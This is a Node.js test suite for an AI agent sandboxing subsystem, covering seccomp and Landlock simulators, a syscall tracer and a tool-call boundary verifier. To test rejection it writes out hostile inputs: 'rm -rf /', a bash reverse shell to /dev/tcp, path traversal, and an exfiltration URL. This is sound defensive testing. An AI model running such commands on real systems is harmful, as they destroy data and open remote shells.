// Role: Unit & Integration Tests for AI Agent Execution Sandboxing Subsystem
// Flow: Test Seccomp BPF -> Test Landlock Rules -> Test eBPF Tracer -> Test AgentToolBoundaryVerifier -> Verify SandboxReceipt

import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import {
  SeccompAction,
  SyscallNumber,
  LandlockAccessFs,
  LandlockMasks,
  SeccompFilterSimulator,
  LandlockRuleset,
  EbpfSyscallTracer,
  SandboxReceipt,
  AgentToolBoundaryVerifier
} from '../src/sandbox/agent_sandbox.mjs';

describe('AI Agent Execution Sandboxing Suite', () => {
  describe('SeccompFilterSimulator', () => {
    test('evaluates allowed and denied syscalls correctly', () => {
      const seccomp = new SeccompFilterSimulator({ defaultAction: SeccompAction.ERRNO });
      seccomp.allow('read').allow('write').deny('ptrace', SeccompAction.KILL_PROCESS);

      const resRead = seccomp.evaluate('read');
      assert.equal(resRead.allowed, true);
      assert.equal(resRead.action, SeccompAction.ALLOW);

      const resPtrace = seccomp.evaluate('ptrace');
      assert.equal(resPtrace.allowed, false);
      assert.equal(resPtrace.action, SeccompAction.KILL_PROCESS);

      const resExec = seccomp.evaluate('execve');
      assert.equal(resExec.allowed, false);
      assert.equal(resExec.action, SeccompAction.ERRNO);
      assert.equal(resExec.errno, 1);
    });

    test('supports argument filter matching', () => {
      const seccomp = new SeccompFilterSimulator();
      // Allow socket only with AF_UNIX (1) at argIndex 0
      seccomp.allow('socket', [{ argIndex: 0, op: '===', value: 1 }]);

      const allowedCall = seccomp.evaluate('socket', [1]);
      assert.equal(allowedCall.allowed, true);

      const deniedCall = seccomp.evaluate('socket', [2]); // AF_INET
      assert.equal(deniedCall.allowed, false);
    });

    test('compiles filter rules into BPF instruction sequence', () => {
      const seccomp = new SeccompFilterSimulator({ arch: 'x86_64' });
      seccomp.allow('read').allow('write');
      const bpf = seccomp.compileBpf();

      assert.ok(Array.isArray(bpf));
      assert.ok(bpf.length >= 5);
      assert.match(bpf[0].op, /BPF_LD/);
      assert.match(bpf[1].comment, /Check arch == x86_64/);
    });
  });

  describe('LandlockRuleset', () => {
    test('enforces path hierarchy and file permissions', () => {
      const workspace = path.resolve('/workspace/project');
      const ruleset = new LandlockRuleset();
      ruleset.addPathBeneathRule(workspace, LandlockMasks.READ_WRITE);

      // Access inside workspace
      const insideFile = path.join(workspace, 'src', 'index.js');
      const checkInside = ruleset.checkPathAccess(insideFile, LandlockAccessFs.READ_FILE);
      assert.equal(checkInside.permitted, true);

      // Access outside workspace
      const outsideFile = path.resolve('/etc/passwd');
      const checkOutside = ruleset.checkPathAccess(outsideFile, LandlockAccessFs.READ_FILE);
      assert.equal(checkOutside.permitted, false);
      assert.match(checkOutside.reason, /outside all permitted Landlock rule hierarchies/);
    });

    test('restricts write operations in read-only hierarchies', () => {
      const readOnlyDir = path.resolve('/opt/ro_data');
      const ruleset = new LandlockRuleset();
      ruleset.addPathBeneathRule(readOnlyDir, LandlockMasks.READ_ONLY);

      const targetFile = path.join(readOnlyDir, 'config.json');
      const readCheck = ruleset.checkPathAccess(targetFile, LandlockAccessFs.READ_FILE);
      assert.equal(readCheck.permitted, true);

      const writeCheck = ruleset.checkPathAccess(targetFile, LandlockAccessFs.WRITE_FILE);
      assert.equal(writeCheck.permitted, false);
      assert.match(writeCheck.reason, /Access violation/);
    });
  });

  describe('EbpfSyscallTracer', () => {
    test('records events, tracks violations, and computes SHA-256 trace digest', () => {
      const tracer = new EbpfSyscallTracer({ maxEvents: 10 });
      tracer.record({ syscall: 'read', allowed: true });
      tracer.record({ syscall: 'ptrace', allowed: false, details: 'Unauthorized syscall' });

      assert.equal(tracer.events.length, 2);
      assert.equal(tracer.violations.length, 1);
      assert.equal(tracer.violations[0].syscall, 'ptrace');

      const digest = tracer.computeTraceDigest();
      assert.equal(typeof digest, 'string');
      assert.equal(digest.length, 64);
    });
  });

  describe('AgentToolBoundaryVerifier & SandboxReceipt', () => {
    test('approves compliant tool calls within workspace', () => {
      const sandboxRoot = path.resolve(process.cwd());
      const verifier = new AgentToolBoundaryVerifier({ sandboxRoot });

      const receipt = verifier.verifyToolCall('read_file', {
        path: path.join(sandboxRoot, 'package.json')
      });

      assert.equal(receipt.verified, true);
      assert.equal(receipt.securityScore, 100);
      assert.equal(receipt.violations.length, 0);
      assert.ok(receipt.receiptHash);
      assert.equal(receipt.receiptHash.length, 64);
    });

    test('detects unauthorized tools and forbidden shell commands', () => {
      const verifier = new AgentToolBoundaryVerifier();

      // 1. Unregistered tool
      const badToolReceipt = verifier.verifyToolCall('system_wipe_root', {});
      assert.equal(badToolReceipt.verified, false);
      assert.ok(badToolReceipt.violations.some((v) => v.includes('not in the permitted whitelist')));

      // 2. Prohibited shell pattern
      const badCmdReceipt = verifier.verifyToolCall('run_command', {
        command: 'rm -rf /'
      });
      assert.equal(badCmdReceipt.verified, false);
      assert.ok(badCmdReceipt.violations.some((v) => v.includes('Forbidden shell command pattern')));

      // 3. Reverse shell payload
      const revShellReceipt = verifier.verifyToolCall('run_command', {
        command: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'
      });
      assert.equal(revShellReceipt.verified, false);
      assert.ok(revShellReceipt.violations.some((v) => v.includes('Reverse shell payload detected')));
    });

    test('detects path traversal out of sandbox boundary', () => {
      const sandboxRoot = path.resolve(process.cwd());
      const verifier = new AgentToolBoundaryVerifier({ sandboxRoot });

      const traversalReceipt = verifier.verifyToolCall('read_file', {
        path: path.join(sandboxRoot, '../../../../Windows/System32/drivers/etc/hosts')
      });

      assert.equal(traversalReceipt.verified, false);
      assert.ok(traversalReceipt.violations.some((v) => v.includes('Path traversal detected') || v.includes('Landlock boundary breach')));
    });

    test('blocks outbound network egress when network is disabled', () => {
      const verifier = new AgentToolBoundaryVerifier({ allowNetwork: false });

      const netReceipt = verifier.verifyToolCall('run_command', {
        url: 'https://evil-exfiltration-server.internal/leak'
      });

      assert.equal(netReceipt.verified, false);
      assert.ok(netReceipt.violations.some((v) => v.includes('Network egress attempted')));
    });
  });
});
